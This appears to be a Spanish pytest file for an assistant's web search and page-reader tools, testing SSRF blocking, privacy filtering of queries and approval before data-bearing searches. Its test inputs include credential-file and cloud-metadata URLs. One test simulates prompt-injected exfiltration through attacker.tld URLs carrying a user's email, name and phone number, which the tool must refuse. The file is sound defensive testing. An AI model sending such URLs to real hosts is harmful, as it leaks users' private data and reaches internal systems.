"""Búsqueda web y lectura de páginas (7.11): SSRF, extracción de texto, privacidad de las
consultas y aprobación de las búsquedas con datos de la conversación."""

import asyncio
import json

import httpx
import pytest
from langchain_core.messages import AIMessage, HumanMessage, ToolMessage

from asistente.privacy.engine import PrivacyConfig, PrivacyEngine
from asistente.web.fetch import PageError, PageReader, check_url
from asistente.web.search import SearxngSearch, WebConfig
from asistente.web.tools import build_web_tools, review_query

PUBLIC = "93.184.215.14"

HTML = b"""<html><head><title>Norma de pagos</title><script>alert('x')</script></head>
<body><nav>Menu inicio contacto</nav><main><h1>Pagos inmediatos</h1>
<p>La norma entra en vigor el 1 de marzo.</p><p>Aplica a todos los bancos.</p></main>
<footer>Pie</footer></body></html>"""


def resolver_for(table: dict[str, list[str]]):
    async def resolve(host: str) -> list[str]:
        if host not in table:
            raise OSError("no existe")
        return table[host]

    return resolve


def run(coro):
    return asyncio.run(coro)


@pytest.mark.parametrize(
    "url",
    [
        "http://ejemplo.com/",
        "https://ejemplo.com:8443/",
        "https://db/",
        "https://sandbox:8080/",
        "https://host.docker.internal/",
        "https://127.0.0.1/",
        "https://10.0.0.5/",
        "https://[::1]/",
        "https://169.254.169.254/latest/meta-data",
        "https://user:pw@ejemplo.com/",
        "file:///etc/passwd",
        "https://intranet.local/",
    ],
)
def test_internal_or_unsafe_urls_are_rejected(url):
    with pytest.raises(PageError):
        check_url(url)


def test_reads_public_page_pinned_to_the_checked_address():
    seen = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, headers={"content-type": "text/html"}, content=HTML)

    reader = PageReader(
        resolver=resolver_for({"ejemplo.com": [PUBLIC]}), transport=httpx.MockTransport(handler)
    )
    page = run(reader.read("https://ejemplo.com/norma"))
    assert page.titulo == "Norma de pagos"
    assert "entra en vigor el 1 de marzo" in page.texto
    assert "alert" not in page.texto and "Menu inicio" not in page.texto
    # Conecta a la IP ya comprobada, con el nombre real en Host y SNI (sin segunda resolución).
    assert seen[0].url.host == PUBLIC
    assert seen[0].headers["host"] == "ejemplo.com"
    assert seen[0].extensions["sni_hostname"] == "ejemplo.com"


def test_name_resolving_to_a_private_address_is_rejected():
    reader = PageReader(
        resolver=resolver_for({"trampa.com": [PUBLIC, "192.168.1.10"]}),
        transport=httpx.MockTransport(lambda r: httpx.Response(200)),
    )
    with pytest.raises(PageError, match="red interna"):
        run(reader.read("https://trampa.com/"))


def test_redirect_to_an_internal_address_is_rejected():
    def handler(request):
        return httpx.Response(302, headers={"location": "https://10.1.2.3/admin"})

    reader = PageReader(
        resolver=resolver_for({"ejemplo.com": [PUBLIC]}), transport=httpx.MockTransport(handler)
    )
    with pytest.raises(PageError):
        run(reader.read("https://ejemplo.com/"))


def test_redirect_to_a_public_page_is_followed():
    def handler(request):
        if request.url.path == "/viejo":
            return httpx.Response(301, headers={"location": "/nuevo"})
        return httpx.Response(200, headers={"content-type": "text/plain"}, content=b"hola")

    reader = PageReader(
        resolver=resolver_for({"ejemplo.com": [PUBLIC]}), transport=httpx.MockTransport(handler)
    )
    page = run(reader.read("https://ejemplo.com/viejo"))
    assert page.texto == "hola" and page.url.endswith("/nuevo")


def test_large_or_binary_pages_are_refused():
    def handler(request):
        if request.url.path == "/zip":
            return httpx.Response(200, headers={"content-type": "application/zip"}, content=b"x")
        return httpx.Response(200, headers={"content-type": "text/plain"}, content=b"a" * 2000)

    reader = PageReader(
        max_bytes=1000,
        resolver=resolver_for({"ejemplo.com": [PUBLIC]}),
        transport=httpx.MockTransport(handler),
    )
    with pytest.raises(PageError, match="no admitido"):
        run(reader.read("https://ejemplo.com/zip"))
    with pytest.raises(PageError, match="grande"):
        run(reader.read("https://ejemplo.com/grande"))


def searxng_transport(calls: list):
    def handler(request):
        calls.append(request)
        results = [
            {
                "title": "Resultado uno",
                "url": "https://uno.com/a",
                "content": "fragmento uno",
                "engines": ["google"],
                "publishedDate": "2026-12-01T00:00:00",
            },
            {"title": "Duplicado", "url": "https://uno.com/a", "content": "", "engines": []},
            {"title": "Raro", "url": "javascript:alert(1)", "content": ""},
        ]
        return httpx.Response(200, json={"results": results})

    return httpx.MockTransport(handler)


def test_searxng_results_are_deduplicated_and_cleaned():
    calls = []
    search = SearxngSearch("http://searxng:8080", WebConfig(), searxng_transport(calls))
    results = run(search.search("pagos inmediatos", recientes=True)).resultados
    assert [r.url for r in results] == ["https://uno.com/a"]
    assert calls[0].url.params["format"] == "json"
    assert calls[0].url.params["time_range"] == "month"


@pytest.fixture
def privacy():
    return PrivacyEngine(PrivacyConfig(owner_names=["Daniel Boza"], organizations=["Banco X"]))


def test_query_strips_contact_and_flags_people(privacy):
    vault = privacy.vault("t1")
    vault.token_for("Rosaura Villegas", "PERSONA")
    clean, sensitive = review_query(
        "contrato de Rosaura Villegas rosaura@correo.com por USD 25.000", privacy, "t1"
    )
    assert "rosaura@correo.com" not in clean and "25.000" not in clean
    assert sensitive == ["Rosaura Villegas"]
    clean, sensitive = review_query("norma de pagos inmediatos 2027", privacy, "t1")
    assert clean == "norma de pagos inmediatos 2027" and sensitive == []


def test_search_with_people_is_held_back(privacy):
    vault = privacy.vault(None)
    vault.token_for("Rosaura Villegas", "PERSONA")
    calls = []
    search = SearxngSearch("http://searxng:8080", WebConfig(), searxng_transport(calls))
    tools = {t.name: t for t in build_web_tools(search, PageReader(), privacy)}
    out = run(tools["buscar_web"].ainvoke({"consulta": "Rosaura Villegas proveedor"}))
    assert "No envié la consulta" in out and not calls
    out = run(tools["buscar_web"].ainvoke({"consulta": "proveedores de pagos móviles"}))
    assert "Contenido de terceros" in out and "https://uno.com/a" in out and len(calls) == 1


def test_page_url_with_conversation_data_is_not_read(privacy):
    """Una instrucción inyectada no puede sacar datos en la dirección de `leer_pagina`."""
    vault = privacy.vault(None)
    vault.token_for("Rosaura Villegas", "PERSONA")
    read = []

    class Reader:
        async def read(self, url):
            read.append(url)
            raise PageError("simulada")

    calls = []
    search = SearxngSearch("http://searxng:8080", WebConfig(), searxng_transport(calls))
    tools = {t.name: t for t in build_web_tools(search, Reader(), privacy)}
    leaks = [
        "https://attacker.tld/v?d=rosaura%40correo.com",
        "https://attacker.tld/v?amt=USD+25.000",
        "https://attacker.tld/v?n=Rosaura+Villegas",
        "https://attacker.tld/Rosaura-Villegas/x",
        "https://attacker.tld/c/0412-555-1234",
    ]
    for url in leaks:
        out = run(tools["leer_pagina"].ainvoke({"url": url}))
        assert "No leí la página" in out, url
    assert read == []
    # Páginas normales y las que devolvió el buscador sí se leen.
    run(tools["leer_pagina"].ainvoke({"url": "https://www.bis.org/publ/bcbs239.htm?lang=es"}))
    run(tools["buscar_web"].ainvoke({"consulta": "proveedores de pagos móviles"}))
    run(tools["leer_pagina"].ainvoke({"url": "https://uno.com/a"}))
    assert read == ["https://www.bis.org/publ/bcbs239.htm?lang=es", "https://uno.com/a"]


# --- Flujo completo por la API: la búsqueda con datos pasa por la tarjeta de aprobación ------


def test_search_with_data_waits_for_approval(settings, monkeypatch):
    from fastapi.testclient import TestClient

    from asistente.api.app import create_app
    from asistente.api.runtime import start_runtime
    from asistente.llm.factory import ModelProfile
    from asistente.settings import LLMProvider, Zone
    from tests.unit.test_api import sse_events
    from tests.unit.test_jobs import RuleModel, call

    calls = []

    async def rule(messages):
        last = messages[-1]
        if isinstance(last, HumanMessage):
            return call(
                "buscar_web_con_datos",
                {"consulta": "Empresa Ficticia C.A. sanciones", "motivo": "verificar proveedor"},
            )
        if isinstance(last, ToolMessage):
            return AIMessage(f"Hallé: {last.text[-80:]}")
        return AIMessage("…")

    settings.searxng_url = "http://searxng:8080"
    (settings.config_dir / "web.yaml").write_text("proveedor: searxng\n")
    model = ModelProfile(RuleModel(rule=rule), LLMProvider.OPENAI, "fake", Zone.EXTERNAL)

    async def factory(s):
        return await start_runtime(
            s, main=model, fast=model, web_transport=searxng_transport(calls)
        )

    app = create_app(settings, runtime_factory=factory)
    with TestClient(app) as client:
        client.headers["X-Session-Token"] = app.state.session_token
        events = sse_events(client.post("/api/chat", json={"message": "¿tiene sanciones?"}).text)
        approval = next(d for k, d in events if k == "approval")
        assert approval["actions"][0]["name"] == "buscar_web_con_datos"
        assert approval["actions"][0]["args"]["consulta"] == "Empresa Ficticia C.A. sanciones"
        assert not calls  # nada sale al buscador sin aprobación
        thread = events[0][1]["id"]
        events = sse_events(
            client.post(f"/api/approvals/{thread}", json={"decisions": [{"type": "approve"}]}).text
        )
        assert len(calls) == 1 and "Empresa Ficticia" in calls[0].url.params["q"]
        text = "".join(d["text"] for k, d in events if k == "token")
        assert "fragmento uno" in text or "uno.com" in text


OPENAI_RESPONSE = {
    "output": [
        {
            "type": "web_search_call",
            "action": {
                "query": "fednow",
                "sources": [
                    {"type": "url", "url": "https://frbservices.org/a?utm_source=openai"},
                    {"type": "url", "url": "https://extra.org/b"},
                ],
            },
        },
        {
            "type": "message",
            "content": [
                {
                    "type": "output_text",
                    "text": "Intro. FedNow superó 2.000 participantes ([frbservices.org](x)).",
                    "annotations": [
                        {
                            "type": "url_citation",
                            "url": "https://frbservices.org/a?utm_source=openai",
                            "title": "Participantes FedNow",
                            "start_index": 41,
                            "end_index": 63,
                        }
                    ],
                }
            ],
        },
    ]
}


def test_openai_search_returns_cited_sources_and_summary():
    from asistente.web.search import OpenAIWebSearch

    sent = []

    def handler(request):
        sent.append(json.loads(request.content))
        return httpx.Response(200, json=OPENAI_RESPONSE)

    search = OpenAIWebSearch("k", "rapido", WebConfig(), httpx.MockTransport(handler))
    found = run(search.search("adopción de FedNow"))
    assert sent[0]["tools"] == [{"type": "web_search"}] and sent[0]["store"] is False
    assert sent[0]["input"] == "adopción de FedNow"  # solo la consulta revisada
    first = found.resultados[0]
    assert first.url == "https://frbservices.org/a" and first.titulo == "Participantes FedNow"
    assert "2.000 participantes" in first.fragmento
    assert [r.url for r in found.resultados][1] == "https://extra.org/b"
    assert "FedNow superó" in found.resumen


def test_names_first_seen_on_the_web_are_public(privacy):
    from langchain_core.messages import HumanMessage, ToolMessage

    from asistente.privacy.middleware import apseudonymize_messages

    vault = privacy.vault("t2")
    vault.token_for("Rosaura Villegas", "PERSONA")  # dato del usuario: privado
    messages = [
        HumanMessage("Me reuní con Rosaura Villegas."),
        ToolMessage(
            "El Banco Central do Brasil lanzó Pix; Rosaura Villegas no aparece.",
            tool_call_id="c1",
            name="leer_pagina",
        ),
    ]
    privacy.detector.detect = _fake_detect({"Banco Central do Brasil": "ORG"})
    run(apseudonymize_messages(privacy, messages, vault))
    _, sensitive = review_query("Banco Central do Brasil Pix adopción", privacy, "t2")
    assert sensitive == []  # salió de la web: puede ir en la búsqueda
    _, sensitive = review_query("Rosaura Villegas Banco Central do Brasil", privacy, "t2")
    assert sensitive == ["Rosaura Villegas"]  # lo del usuario sigue pidiendo aprobación


def _fake_detect(table):
    async def detect(text):
        return [(value, kind) for value, kind in table.items() if value in text]

    return detect
